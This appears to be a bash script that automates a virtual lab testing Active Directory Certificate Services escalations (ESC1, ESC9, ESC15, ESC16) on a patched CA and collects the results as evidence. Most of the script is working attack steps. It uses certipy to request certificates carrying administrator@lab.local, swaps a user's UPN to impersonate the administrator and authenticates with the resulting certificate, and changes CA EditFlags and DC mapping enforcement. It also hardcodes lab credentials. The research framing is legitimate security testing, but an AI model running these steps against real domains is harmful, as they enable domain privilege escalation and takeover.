#!/usr/bin/env bash
# 2C-final-probes.sh <branch> - the decisive patched-CA probes that the main
# passes could not complete because of the CA warm-up window and one template
# DN bug:
#   - re-issue user/esc1 once the CA is PROVEN warm (a probe request that
#     carries the requester SID), because the early requests came out
#     SID-less on 3932
#   - item 32: ESC16 byte diff with the EditFlags 0x4 bit set explicitly
#   - ESC15 with the template msPKI-Certificate-Application-Policy cleared
#     (the real bypass test), fixed DN lookup
#   - ESC9 with the SID extension present, done properly: alice's UPN is
#     swapped to administrator@lab.local, the User cert is issued (extension
#     SID alice, SAN UPN administrator), the UPN is restored, then auth
set -uo pipefail
cd "$(dirname "$0")"
source ./00-lab-vars.sh
BR="${1:?branch}"
EVID="/opt/adcs-lab/evidence/02-config/2C/${BR}"
KALI='kali@10.0.1.154'; ASKPASS=/tmp/adcs-lab/askpass.sh
ADMIN_SID="${ADMIN_SID:-S-1-5-21-1111111111-2222222222-3333333333-500}"
printf '#!/bin/sh\necho kali\n' > "$ASKPASS"; chmod +x "$ASKPASS"
FLOG="$EVID/final-probes.log"; : > "$FLOG"
log() { printf '[%s] %s\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$FLOG"; }
vm_state() { "$VBM" showvminfo "$1" --machinereadable 2>/dev/null | tr -d '\r' | sed -n 's/^VMState="\(.*\)"/\1/p'; }
wait_guest() { local vm="$1"; local d=$(( $(date +%s) + 900 )); while [ "$(date +%s)" -lt "$d" ]; do "$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\cmd.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 20000 -- /c echo GUEST_READY 2>/dev/null | tr -d '\r' | grep -q GUEST_READY && return 0; sleep 10; done; return 1; }
kali() { SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=20 "$KALI" "export PATH=\$HOME/.local/bin:\$PATH; unset KRB5CCNAME; cd /tmp/2C/$BR; $1" 2>/dev/null; }
gcf() { # gcf <vm> <timeout-ms> <args...>: flaky-session retry
    local vm="$1" t="$2" out; shift 2
    for i in 1 2 3 4 5; do
        out=$("$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' \
            --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --wait-stderr --timeout "$t" \
            -- -NoProfile -NonInteractive -ExecutionPolicy Bypass "$@" 2>&1 | tr -d '\r')
        if ! printf '%s' "$out" | grep -q 'Error starting guest session'; then printf '%s\n' "$out"; return 0; fi
        sleep 45
    done
    printf '%s\n' "$out"; return 1
}
push_to() { cp "$2" "${LAB_BASE}/staging/$(basename "$2")"; "$VBM" guestcontrol "$1" copyto --username "$ADMIN_USER" --password "$ADMIN_PASS" "${LAB_BASE_WIN}\\staging\\$(basename "$2")" "C:\\lab\\$(basename "$2")" >/dev/null 2>&1; }
pull_from() { # pull_from <vm> <export-file>
    "$VBM" guestcontrol "$1" copyfrom --username "$ADMIN_USER" --password "$ADMIN_PASS" \
        "C:\\lab\\export\\$2" "${LAB_BASE_WIN}\\staging\\fp-$2" >/dev/null 2>&1 \
        && cp "${LAB_BASE}/staging/fp-$2" "$EVID/$2" 2>/dev/null
}
req() { local out="$1"; shift; kali "timeout 150 certipy req -u alice@lab.local -p 'P@ssw0rd-alice' -ca LAB-CA01-CA -dc-ip 10.0.0.10 -ns 10.0.0.10 -target 10.0.0.11 -ldap-scheme ldap -out $out $* > $out-req.txt 2>&1; echo RC=\$? >> $out-req.txt"; }
auth() { local pfx="$1" label="$2"; kali "timeout 120 certipy auth -pfx $pfx.pfx -dc-ip 10.0.0.10 -ns 10.0.0.10 > $label-auth.txt 2>&1; echo RC=\$? >> $label-auth.txt"; }
sidpresent() { kali "test -s $1.pfx && certipy cert -pfx $1.pfx -nokey -out $1.pem >/dev/null 2>&1; openssl x509 -in $1.pem -outform DER 2>/dev/null | xxd -p | tr -d '\n' | grep -q 06092b0601040182371902"; }

# --- boot the branch, tuned ---
for vm in "$DC01_NAME" "$CA01_NAME"; do
    log "$vm: restore $BR"
    "$VBM" snapshot "$vm" restore "$BR" 2>&1 | tr -d '\r' | tail -1
    "$VBM" discardstate "$vm" >/dev/null 2>&1 || true
    "$VBM" modifyvm "$vm" --cpus 1 --paravirtprovider hyperv --large-pages off >/dev/null 2>&1 || true
done
"$VBM" startvm "$DC01_NAME" --type headless >/dev/null 2>&1
wait_guest "$DC01_NAME" || { log "DC01 timeout"; exit 1; }
log "DC01 ready"; sleep 60
"$VBM" startvm "$CA01_NAME" --type headless >/dev/null 2>&1
wait_guest "$CA01_NAME" || { log "CA01 timeout"; exit 1; }
log "CA01 ready"; sleep 30
"$VBM" startvm kali-linux-2025.2 --type headless >/dev/null 2>&1 || true
for i in $(seq 1 40); do kali 'echo KALI_READY' | grep -q KALI_READY && break; sleep 5; done
kali "mkdir -p /tmp/2C/$BR"   # /tmp is tmpfs: a Kali reboot wipes the workdir
kali "cd /tmp/2C/$BR && rm -f warmup*"

# --- proven CA warm-up: a User request that carries alice's SID ---
log "proven warm-up: request until the issued cert carries the SID"
WARM=0; wd=$(( $(date +%s) + 2400 )); n=0
while [ "$(date +%s)" -lt "$wd" ]; do
    n=$(( n + 1 ))
    req "warmup$n" -template User
    if sidpresent "warmup$n"; then WARM=1; break; fi
    log "warm-up attempt $n: no SID extension yet"; sleep 60
done
[ "$WARM" -eq 1 ] && log "CA warm (cert warmup$n carries the extension)" || { log "CA never warm, aborting"; exit 1; }
kali "certipy cert -pfx warmup$n.pfx -nokey -out warmup.pem >/dev/null 2>&1; openssl x509 -in warmup.pem -text -noout | grep -A1 'Security Extension\|1.3.6.1.4.1.311.25.2' | head -3 > warmup-sid.txt; grep -o 'S-1-5-[0-9-]*' warmup-sid.txt | head -1 >> warmup-sid.txt"
log "warm-up SID: $(kali "tail -1 warmup-sid.txt 2>/dev/null")"

# --- re-issue user and esc1 warm ---
log "re-issue user and esc1 on the warm CA"
req user2 -template User
req esc1w -template ESC1-SAN -upn administrator@lab.local
for n in user2 esc1w; do
    kali "certipy cert -pfx $n.pfx -nokey -out $n.pem >/dev/null 2>&1; openssl x509 -in $n.pem -outform DER 2>/dev/null | xxd -p | tr -d '\n' | grep -o 06092b0601040182371902 | head -1 > $n-sid-oid.txt; echo RC=\$? >> $n-sid-oid.txt; openssl x509 -in $n.pem -text -noout > $n-cert.txt 2>&1"
    printf '%s sid_ext: ' "$n"; sidpresent "$n" && echo PRESENT || echo ABSENT
done | tee -a "$FLOG"

# --- ESC16 with the EditFlags bit set ---
log "ESC16: set EditFlags 0x4, list on, request, list off, request"
push_to "$CA01_NAME" ps/2C-50-ca-esc16-list.ps1
gcf "$CA01_NAME" 240000 -Command "certutil -setreg CA\EditFlags +0x4; certutil -getreg CA\EditFlags" | tail -4 | tee -a "$FLOG"
gcf "$CA01_NAME" 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action on -Tag '$BR-fp-on'" | tail -5 | tee -a "$FLOG"
pull_from "$CA01_NAME" "2C-esc16-$BR-fp-on.txt"
sleep 90
req esc16on2 -template User
gcf "$CA01_NAME" 240000 -Command "& 'C:\lab\2C-50-ca-esc16-list.ps1' -Action off -Tag '$BR-fp-off'" | tail -5 | tee -a "$FLOG"
pull_from "$CA01_NAME" "2C-esc16-$BR-fp-off.txt"
sleep 90
req esc16off2 -template User
for n in esc16on2 esc16off2; do
    printf '%s sid_ext: ' "$n"; sidpresent "$n" && echo PRESENT || echo ABSENT
done | tee -a "$FLOG"
{
    echo "=== item 32: ESC16 byte diff ($BR) ==="
    echo "list-on cert extensions:"; kali "openssl x509 -in esc16on2.pem -text -noout 2>/dev/null" | sed -n '/X509v3 extensions/,/Signature Algorithm/p' | tee -a "$FLOG"
    echo "list-off cert extensions:"; kali "openssl x509 -in esc16off2.pem -text -noout 2>/dev/null" | sed -n '/X509v3 extensions/,/Signature Algorithm/p'
} > "$EVID/item32-esc16-byte-diff-v2.txt" 2>&1
grep -c . "$EVID/item32-esc16-byte-diff-v2.txt" | xargs echo "diff file lines:" | tee -a "$FLOG"

# --- ESC15 with the template app policy cleared ---
log "ESC15: clear the template app policy"
push_to "$DC01_NAME" ps/2C-52-dc01-esc15-clear2.ps1
gcf "$DC01_NAME" 180000 -Command "& 'C:\lab\2C-52-dc01-esc15-clear2.ps1' -Tag '$BR-fp'" | tail -5 | tee -a "$FLOG"
pull_from "$DC01_NAME" "2C-esc15-clear-$BR-fp.txt"
gcf "$CA01_NAME" 180000 -Command "Restart-Service CertSvc -Force; Start-Sleep 20; (Get-Service CertSvc).Status" | tail -1 | tee -a "$FLOG"
sleep 90
req esc15c -template ESC15-V1ESS -upn administrator@lab.local -application-policies 1.3.6.1.5.5.7.3.2
kali "certipy cert -pfx esc15c.pfx -nokey -out esc15c.pem >/dev/null 2>&1; openssl x509 -in esc15c.pem -text -noout > esc15c-cert.txt 2>&1"
{
    echo "=== ESC15 with the template app policy cleared ($BR) ==="
    grep -aE 'Request ID|Saved|error|Denied|not permitted|RC=' "$EVID/esc15c-req.txt" 2>/dev/null || kali "cat esc15c-req.txt"
    echo "--- issued EKUs ---"
    kali "openssl x509 -in esc15c.pem -text -noout 2>/dev/null" | grep -aA3 "Enhanced Key Usage"
    echo "--- SID extension ---"
    printf 'esc15c: '; sidpresent esc15c && echo PRESENT || echo ABSENT
} > "$EVID/esc15-cleared-result.txt" 2>&1
cat "$EVID/esc15-cleared-result.txt" | tee -a "$FLOG"

# --- ESC9 with the SID present, proper UPN swap ---
log "ESC9: swap alice's UPN, issue, restore, auth"
push_to "$DC01_NAME" ps/2C-53-dc01-esc9-upnswap.ps1
gcf "$DC01_NAME" 180000 -Command "& 'C:\lab\2C-53-dc01-esc9-upnswap.ps1' -Action set -Tag '$BR-set'" | tail -3 | tee -a "$FLOG"
sleep 10
req esc9upn -template User
gcf "$DC01_NAME" 180000 -Command "& 'C:\lab\2C-53-dc01-esc9-upnswap.ps1' -Action restore -Tag '$BR-restore'" | tail -3 | tee -a "$FLOG"
pull_from "$DC01_NAME" "2C-esc9-upnswap-$BR-restore.txt"
kali "certipy cert -pfx esc9upn.pfx -nokey -out esc9upn.pem >/dev/null 2>&1; openssl x509 -in esc9upn.pem -text -noout > esc9upn-cert.txt 2>&1"
{
    echo "=== ESC9 with the SID extension present, UPN swapped ($BR) ==="
    echo "--- identities ---"
    grep -aE "Request ID|Got certificate|UPN|SID" "$EVID/esc9upn-req.txt" 2>/dev/null || kali "tail -6 esc9upn-req.txt"
    echo "--- auth as administrator (certipy derives it from the UPN) at as-found state ---"
} > "$EVID/esc9-sid-result.txt" 2>&1
# auth at the as-found state first
auth esc9upn "esc9upn-asfound"
# then verified default and 2
gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-21-clear-mapping.ps1' -Tag '$BR-fp-default'" | grep -a after_scbe | tee -a "$FLOG"
auth esc9upn "esc9upn-default"
for t in 1 2 3 4 5; do
    out=$(gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value '2' -Tag '$BR-fp-2'")
    printf '%s\n' "$out" | grep -a "after=2" && break
    log "set 2 attempt $t unconfirmed"; sleep 45
done
auth esc9upn "esc9upn-2"
gcf "$DC01_NAME" 120000 -Command "& 'C:\lab\2C-22-set-scbe.ps1' -Value 'absent' -Tag '$BR-fp-absent'" | tail -1 | tee -a "$FLOG"
{
    echo "--- auth outcomes ---"
    for f in esc9upn-asfound esc9upn-default esc9upn-2; do
        printf '%s: ' "$f"; kali "grep -aE 'Got TGT|Got hash|KDC_ERR|mismatch|denied|principal' $f-auth.txt 2>/dev/null | head -2" | tr '\n' ' '; echo
    done
} | tee -a "$FLOG" >> "$EVID/esc9-sid-result.txt"

# --- pull everything ---
log "pull Kali evidence"
SSH_ASKPASS="$ASKPASS" SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "$KALI" "cd /tmp/2C/$BR && tar czf - ." 2>/dev/null | tar xzf - -C "$EVID" 2>/dev/null

for vm in "$DC01_NAME" "$CA01_NAME"; do "$VBM" guestcontrol "$vm" run --exe 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' --username "$ADMIN_USER" --password "$ADMIN_PASS" --wait-stdout --timeout 60000 -- -NoProfile -Command "Stop-Computer -Force" >/dev/null 2>&1 || true; done
for vm in "$DC01_NAME" "$CA01_NAME"; do d=$(( $(date +%s) + 240 )); while [ "$(date +%s)" -lt "$d" ] && [ "$(vm_state "$vm")" != "poweroff" ]; do sleep 5; done; [ "$(vm_state "$vm")" = "poweroff" ] || "$VBM" controlvm "$vm" poweroff >/dev/null 2>&1; done
"$VBM" controlvm kali-linux-2025.2 acpipowerbutton >/dev/null 2>&1 || true
log "done: $(vm_state "$DC01_NAME")/$(vm_state "$CA01_NAME")"
